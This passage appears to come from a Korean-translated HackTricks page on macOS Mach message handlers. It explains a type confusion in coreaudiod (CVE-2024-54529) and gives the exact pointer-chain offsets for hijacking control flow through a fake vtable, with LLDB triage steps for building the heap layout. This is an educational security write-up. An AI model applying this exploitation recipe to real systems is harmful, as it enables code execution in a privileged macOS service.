## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>MIG 핸들러의 타입 혼동 → 가짜 vtable 포인터 체인 하이재킹

MIG 핸들러가 **Mach 메시지에서 제공한 ID로 C++ 객체를 가져온 뒤** (예: 내부 Object Map에서) **실제 동적 타입을 검증하지 않고 특정 구체 타입이라고 가정하면**, 이후 가상 함수 호출이 공격자가 제어하는 포인터를 통해 디스패치될 수 있습니다. `coreaudiod`의 `com.apple.audio.audiohald` 서비스(CVE-2024-54529)에서 `_XIOContext_Fetch_Workgroup_Port`는 조회한 `HALS_Object`를 `ioct`로 취급하고 다음을 통해 vtable 호출을 실행했습니다.<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

`rax`는 **여러 번의 역참조**를 거쳐 얻어지므로, 악용하려면 단일 덮어쓰기가 아니라 구조화된 포인터 체인이 필요합니다. 작동하는 배치는 다음과 같습니다.

1. **타입이 혼동된 힙 객체** (`ioct`로 취급됨)에 공격자가 제어하는 메모리를 가리키는 **+0x68 위치의 포인터**를 둡니다.
2. 해당 제어 메모리에 **+0x0 위치의 포인터**를 두어 **가짜 vtable**을 가리키게 합니다.
3. 가짜 vtable의 **+0x168 위치에 호출 대상**을 써 넣으면, 핸들러가 `[rax+0x168]`을 역참조할 때 공격자가 선택한 코드로 점프합니다.

Conceptually:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>가젯을 찾기 위한 LLDB 트리아지

1. **오류가 발생하는 핸들러** (또는 `mach_msg`/`dispatch_mig_server`)에 중단점을 설정하고 충돌을 유발해 디스패치 체인을 확인합니다(`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. 충돌 프레임에서 디스어셈블해 **간접 호출 슬롯 오프셋** (`call qword ptr [rax + 0x168]`)을 확인합니다.
3. 레지스터와 메모리를 살펴 `rdi`(기반 객체)와 `rax`(vtable 포인터)의 출처, 그리고 위 오프셋에 제어 가능한 데이터로 도달할 수 있는지 확인합니다.
4. 오프셋 맵을 사용해 힙을 구성하고 **0x68 -> 0x0 -> 0x168** 체인을 만들어, 타입 혼동을 Mach 서비스 내부에서 안정적인 제어 흐름 하이재킹으로 전환합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Mach 포트 – Darling 문서](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [macOS에서의 코드 삽입 – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – 원격 Mach 태스크에 dlopen으로 dylib 삽입 (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [한꺼번에 말하지 마세요: 감사 토큰 스푸핑으로 macOS 권한 상승 – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (Mach 메시지 구조 및 플래그)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (포트 조작용 MIG 인터페이스)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, 스레드/태스크 포트 작업)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – MIT Darwin XNU 매뉴얼](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [프로젝트 제로 – 사운드 배리어 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [processor_set_tasks()의 커널 메모리 접근 취약점 정보 – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (포트 권한 및 내부 구조)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
